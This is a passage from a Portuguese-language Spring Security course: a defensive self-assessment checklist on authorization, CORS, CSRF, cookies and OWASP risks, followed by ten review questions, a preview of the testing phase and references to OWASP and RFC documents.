- [ ] Uso `@EnableMethodSecurity`, `@PreAuthorize` e beans de autorização.
- [ ] Previno BOLA/IDOR filtrando pelo dono **na consulta**.
- [ ] Evito mass assignment com DTOs e nunca aceito o `clienteId` do cliente.

### CORS, CSRF e API

- [ ] Explico a Same-Origin Policy, o preflight e por que CORS **não** protege a API.
- [ ] Configuro CORS central com origens explícitas.
- [ ] Sei **quando** o CSRF é necessário (cookies) e quando pode ser desligado (Bearer).
- [ ] Defino cookies com `HttpOnly`, `Secure` e `SameSite`.
- [ ] Aplico rate limit, limites de tamanho e paginação máxima.
- [ ] Gerencio segredos fora do código e mascaro dados sensíveis em logs.

### OWASP

- [ ] Reconheço e corrijo SQL injection (parâmetros e *allowlist* de `ORDER BY`).
- [ ] Explico XSS, SSRF, desserialização insegura e *path traversal*, e suas defesas.
- [ ] Rodo *scan* de dependências e de segredos.
- [ ] Faço uma modelagem de ameaças simples (STRIDE).

### Projeto integrador

- [ ] Cadastro, login, refresh, logout, recuperação de senha e perfis funcionando.
- [ ] Todos os critérios de aceite de segurança verificados.
- [ ] README com variáveis, decisões e ameaças consideradas.
- [ ] Consigo explicar, de ponta a ponta, o que acontece em um `POST /api/auth/login`.

### Teste final: você consegue responder?

1. Qual a diferença entre 401 e 403, e quando cada um deve ser usado?
2. Por que o BCrypt gera hashes diferentes para a mesma senha e como a verificação ainda funciona?
3. Por que não se coloca dado sensível no payload de um JWT?
4. Como revogar um access token JWT antes de expirar? Quais os custos de cada estratégia?
5. Para que servem o `state`, o `nonce` e o PKCE?
6. Por que o ID token não deve ser enviado à API?
7. Por que desabilitar o CSRF é seguro numa API Bearer e perigoso com cookies?
8. O CORS protege a minha API de um acesso por `curl`? Por quê?
9. O usuário A consegue ler o pedido do usuário B? Onde na sua API isso é barrado?
10. Por que guardar só o **hash** do refresh token e do token de recuperação?

### Próximo passo

Com a API protegida, a **Fase 7 — Testes e qualidade de software** ensina a **provar que ela é segura e correta**: JUnit 5, Mockito, AssertJ, Spring Boot Test, **Spring Security Test**, MockMvc e **Testcontainers** com Postgres real. Os testes negativos de autorização que você começou aqui viram parte de uma suíte automatizada completa.

### Referências

- [Spring Security Reference](https://docs.spring.io/spring-security/reference/)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/) e [OWASP API Security Top 10](https://owasp.org/API-Security/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/) (senhas, JWT, CSRF, CORS…)
- [RFC 7519 (JWT)](https://www.rfc-editor.org/rfc/rfc7519), [RFC 6749 (OAuth 2.0)](https://www.rfc-editor.org/rfc/rfc6749), [RFC 7636 (PKCE)](https://www.rfc-editor.org/rfc/rfc7636)
- [OpenID Connect Core](https://openid.net/specs/openid-connect-core-1_0.html)
